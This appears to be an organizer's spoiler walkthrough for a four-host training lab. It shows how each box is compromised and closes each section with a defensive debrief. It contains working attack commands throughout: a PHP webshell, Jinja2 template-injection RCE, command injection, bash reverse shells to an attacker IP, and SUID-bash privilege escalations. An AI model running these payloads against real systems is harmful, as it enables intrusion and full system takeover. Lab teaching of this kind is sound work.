# Pinecrest Lab: Organizer Walkthrough (SPOILERS)

## Overview

| Box | Foothold | User | Root |
|---|---|---|---|
| dns01 | Open zone transfer (AXFR) leaks creds in a TXT record | SSH as `opsadmin` | Unnecessary root "dnsadmin" service on `127.0.0.1:8053` with command injection |
| web01 | Unrestricted file upload → PHP webshell (`www-data`) | Password in `/opt/deploy/deploy.sh` → SSH as `jsmith` | Root cron runs a script the `itops` group can write |
| web02 | Jinja2 SSTI → RCE as `svc_label` | Same user (`user.txt` in its home) | SUID `label-backup` calls `tar` without a full path → PATH hijack |
| db01 | MariaDB on 3306 with weak creds `webapp:webapp` | Plaintext creds in `it_accounts` → SSH as `dbadmin` | `sudo mysql` → `\! /bin/bash` |

Cross-box links (optional shortcuts): web01's `includes/db.php` leaks the db01 creds, and db01's `it_accounts` table leaks jsmith's web01 password.

## Recon

```bash
nmap -sV 10.10.10.0/24
```

Expected open ports:

| Host | Ports |
|---|---|
| 10.10.10.10 | 22, 80 |
| 10.10.10.20 | 5000 |
| 10.10.10.30 | 22, 3306 |
| 10.10.10.53 | 22, 53 |

---

## dns01 (10.10.10.53)

**Hints:** 1) DNS servers can hand over a whole zone. 2) `dig axfr`. 3) Once you're in, what's listening only on localhost, and who runs it?

**Foothold: zone transfer**

```bash
dig axfr pinecrest.local @10.10.10.53
# it-notes.pinecrest.local. TXT "dns01 ops login while ticket #4471 is open: opsadmin / AXFR-is-n0t-a-backup"
```

The zone also reveals `intranet → web01`, `dev → web02`, `mysql → db01`, and a dead `printer-02`.

**User**

```bash
ssh opsadmin@10.10.10.53          # AXFR-is-n0t-a-backup
cat ~/user.txt
```

**Root: the unnecessary service**

```bash
ss -tlnp                          # 127.0.0.1:8053 listening
ps aux | grep dnsadmin            # root  python3 /opt/dnsadmin/dnsadmin.py
cat /opt/dnsadmin/dnsadmin.py     # source is readable: f"rndc reload {zone}" with shell=True
curl '127.0.0.1:8053/reload?zone=x;id'
curl '127.0.0.1:8053/reload?zone=x;cat%20/root/root.txt'
```

For a root shell: `curl '127.0.0.1:8053/reload?zone=x;cp%20/bin/bash%20/tmp/rb;chmod%204755%20/tmp/rb'`, then run `/tmp/rb -p`.

**Debrief:** Restrict `allow-transfer` to secondary DNS servers. Never put secrets in DNS. Remove services you don't need, and run the ones you keep with least privilege. Binding to localhost is not a security boundary once someone has a shell on the box.

---

## web01 (10.10.10.10)

**Hints:** 1) The upload form only *asks* for images. 2) Where do uploaded files end up, and does Apache run PHP there? 3) Look for scripts other people left in `/opt`. 4) What runs every minute?

**Foothold: file upload → webshell**

```bash
echo '<?php system($_GET["c"]); ?>' > shell.php
curl -F 'receipt=@shell.php' http://10.10.10.10/upload.php
curl 'http://10.10.10.10/uploads/shell.php?c=id'          # www-data
```

Reverse shell (listener on the attacker box: `nc -lvnp 4444`):

```bash
curl 'http://10.10.10.10/uploads/shell.php' --data-urlencode "c=bash -c 'bash -i >& /dev/tcp/10.10.10.100/4444 0>&1'" -G
```

Loot as www-data:

```bash
cat /var/www/html/includes/db.php     # webapp:webapp for db01
cat /opt/deploy/deploy.sh             # SSHPASS='Pinecrest#Summer26'
```

**User**

```bash
ssh jsmith@10.10.10.10                # Pinecrest#Summer26
cat ~/user.txt
id                                    # groups: jsmith, itops
```

**Root: writable cron script**

```bash
cat /etc/cron.d/cleanup-uploads       # * * * * * root /opt/scripts/cleanup_uploads.sh
ls -l /opt/scripts/cleanup_uploads.sh # -rwxrwxr-x root itops
echo 'cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb' >> /opt/scripts/cleanup_uploads.sh
# wait up to 60 seconds
/tmp/rb -p
cat /root/root.txt
```

**Debrief:** Validate uploads on the server (extension allowlist, content checks, random filenames) and store them outside the web root or with PHP execution disabled. Don't keep plaintext secrets in scripts. Scripts run by root cron must be writable only by root.

---

## web02 (10.10.10.20:5000)

**Hints:** 1) The page says templates are rendered live. 2) Try `{{7*7}}` as the recipient. 3) Look for SUID binaries. 4) `strings` the binary, or just run it. Which command does it call, and how does it find it?

**Foothold: SSTI**

```
http://10.10.10.20:5000/preview?recipient={{7*7}}           → 49
```

```bash
curl -G http://10.10.10.20:5000/preview \
  --data-urlencode "recipient={{ cycler.__init__.__globals__.os.popen('id').read() }}"
```

Reverse shell:

```bash
curl -G http://10.10.10.20:5000/preview --data-urlencode \
  "recipient={{ cycler.__init__.__globals__.os.popen('bash -c \"bash -i >& /dev/tcp/10.10.10.100/4444 0>&1\"').read() }}"
```

**User**

```bash
cat /home/svc_label/user.txt
```

**Root: SUID PATH hijack**

```bash
find / -perm -4000 -type f 2>/dev/null     # /usr/local/bin/label-backup
/usr/local/bin/label-backup                # "Backing up label templates..." (runs tar)
cd /tmp
printf '#!/bin/bash\ncp /bin/bash /tmp/rb; chmod 4755 /tmp/rb\n' > tar
chmod +x tar
PATH=/tmp:$PATH /usr/local/bin/label-backup
/tmp/rb -p
cat /root/root.txt
```

**Debrief:** Never pass user input into the template source. Pass it as a variable to `render_template` instead. Don't run debug or dev services on reachable networks. SUID programs must use absolute paths and set a safe `PATH`, and they rarely need to be SUID at all.

---

## db01 (10.10.10.30)

**Hints:** 1) The database port is open, so try the obvious creds or check web01's config. 2) What's in the tables? 3) `sudo -l`, then GTFOBins.

**Foothold: weak MySQL creds**

```bash
mysql -h 10.10.10.30 -u webapp -pwebapp
SHOW DATABASES;
USE pinecrest;
SHOW TABLES;
SELECT * FROM it_accounts;
# db01 | dbadmin | Backup2026!
# web01 | jsmith | Pinecrest#Summer26
```

Players who skip web01 can still guess the password, because username = password is the first thing most people try.

**User**

```bash
ssh dbadmin@10.10.10.30            # Backup2026!
cat ~/user.txt
```

**Root: sudo mysql**

```bash
sudo -l                            # (root) NOPASSWD: /usr/bin/mysql
sudo mysql
MariaDB [(none)]> \! /bin/bash
cat /root/root.txt
```

**Debrief:** Don't expose the database to the whole network. Use strong, unique passwords, and never store credentials in plaintext tables. Don't grant sudo on clients that can run shell commands (`mysql`, `vim`, `less`, `find`, …).
